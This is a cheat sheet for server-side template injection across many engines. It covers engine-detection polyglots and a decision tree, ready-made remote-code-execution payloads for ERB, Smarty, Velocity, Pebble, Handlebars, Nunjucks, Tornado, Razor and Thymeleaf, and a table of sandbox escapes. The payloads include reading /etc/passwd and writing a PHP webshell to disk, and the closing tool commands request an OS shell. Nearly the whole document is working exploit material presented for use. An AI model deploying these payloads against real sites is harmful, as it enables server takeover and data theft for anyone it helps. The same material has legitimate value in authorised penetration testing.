# Multi-Engine RCE Payload Cheat Sheet and Sandbox Escape

## Universal detection polyglot

Deliver it in one shot and infer the engine from how the response differs:

```text
${{<%[%'"}}%\
```

Step-by-step polyglot probing sequence:

```text
{{7*7}}        → 49 means Jinja2/Twig/Tornado/Nunjucks family
${7*7}         → 49 means FreeMarker/Velocity/Thymeleaf/Mako/EL family
<%= 7*7 %>     → 49 means ERB/Slim/ASP/Mojolicious
#{7*7}         → 49 means Pug/Jade/FreeMarker(legacy)
@(2+2)         → 4  means Razor (.NET)
{7*7}          → 49 means Smarty
{{7*'7'}}      → 7777777 confirms Jinja2; → 49 confirms Twig
```

## Engine identification decision tree (full version)

```text
Input {{7*7}}
├─ Returns 49
│  ├─ {{7*'7'}} → 7777777 → Jinja2 (Python)
│  ├─ {{7*'7'}} → 49      → Twig (PHP)
│  └─ {{7*'7'}} → error   → Tornado / Nunjucks (check the Server header)
├─ Returns ${7*7} (verbatim) → not an expression language
├─ Error/empty → a WAF may be present, switch syntax ↓
│
Input ${7*7}
├─ Returns 49
│  ├─ ${.version} has a value    → FreeMarker (Java)
│  ├─ ${T(java.lang.Math).random()} has a value → Spring EL / Thymeleaf
│  └─ otherwise → Velocity / Mako / Java EL
│
Input <%= 7*7 %>
├─ Returns 49 → ERB (Ruby) / ASP / Mojolicious
│
Input #{7*7}
├─ Returns 49 → Pug/Jade (Node.js)
│
Input @(2+2)
├─ Returns 4  → Razor (.NET)
│
Input {7*7}
├─ Returns 49 → Smarty (PHP)
```

## Multi-engine RCE payload cheat sheet

### ERB (Ruby)

```ruby
<%= system("id") %>
<%= `cat /etc/passwd` %>
<%= File.open('/etc/passwd').read %>
<%= IO.popen('id').readlines() %>
```

### Smarty (PHP)

```php
{system('id')}
{$smarty.version}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

Note: `{php}...{/php}` is deprecated as of Smarty v3.

### Velocity (Java)

```java
#set($s="")
#set($rt=$s.getClass().forName("java.lang.Runtime").getRuntime())
#set($proc=$rt.exec("id"))
#set($out=$proc.getInputStream())
#set($sc=$s.getClass().forName("java.util.Scanner"))
$sc.getConstructor($out.getClass()).newInstance($out).useDelimiter("\A").next()
```

### Pebble (Java)

Older versions (< 3.0.9):

```java
{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
```

Newer versions (>= 3.0.9):

```java
{% set cmd = 'id' %}
{% set bytes = (1).TYPE
     .forName('java.lang.Runtime')
     .methods[6]
     .invoke(null,null)
     .exec(cmd)
     .inputStream
     .readAllBytes() %}
{{ (1).TYPE
     .forName('java.lang.String')
     .constructors[0]
     .newInstance(([bytes]).toArray()) }}
```

### Handlebars (Node.js)

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Nunjucks (Node.js)

```javascript
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

### Tornado (Python)

```python
{% import os %}{{os.system('id')}}
```

### Razor (.NET)

```csharp
@System.Diagnostics.Process.Start("cmd.exe","/c whoami")
@(1+2)
```

Reflection to bypass the blacklist (load a DLL at runtime):

```text
{"a".GetType().Assembly.GetType("System.Reflection.Assembly").GetMethod("LoadFile").Invoke(null,"/path/to/System.Diagnostics.Process.dll".Split("?")).GetType("System.Diagnostics.Process").GetMethods().GetValue(0).Invoke(null,"/bin/bash,-c whoami".Split(","))}
```

### Thymeleaf (Java / Spring)

```java
${T(java.lang.Runtime).getRuntime().exec('id')}
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```

Swap the expression prefix: if `${...}` doesn't work, try `#{...}`, `*{...}`, `@{...}`, `~{...}`.

## Sandbox-escape tricks (by engine)

| Engine | Restricted scenario | Escape method |
|------|---------|---------|
| FreeMarker | `?new()` disabled | Use the `?api` built-in to call `class.forName()` and execute via reflection |
| FreeMarker | `<#assign>` filtered | Inline it instead with `${"...Execute"?new()("id")}` |
| FreeMarker | version < 2.3.30 | Use the classLoader chain to load an ObjectWrapper and bypass the sandbox |
| Pebble | >= 3.0.9 blocks direct exec | Get Runtime via the `(1).TYPE.forName()` reflection chain |
| Twig | 2.x/3.x sandbox | `{['id']|filter('system')}` or `sort('system')` |
| Smarty v3 | `{php}` deprecated | Use `{system('cmd')}` or write a webshell to disk |
| Handlebars | no direct code execution | Prototype chain: `string.sub.constructor` to build a Function |
| Nunjucks | no eval | `range.constructor(...)()` builds a function to execute |
| Thymeleaf | dynamic templates unsupported by default | Abuse preprocessing `__${...}__` or Spring View path injection |
| Razor (.NET) | class blacklist | `System.Reflection.Assembly.LoadFile/Load` to load at runtime |
| Velocity | SecurityManager | `String.forName("java.lang.Runtime")` reflection bypass |

## Automation tools

```bash
# TInjA — polyglot automatic engine detection
tinja url -u "http://target/?name=test" -H "Cookie: sess=xxx"

# SSTImap — multi-engine automated exploitation
python3 sstimap.py -u "http://target/?name=test" -s

# Tplmap — the veteran SSTI exploitation tool
python2.7 tplmap.py -u "http://target/?name=*" --os-shell
```
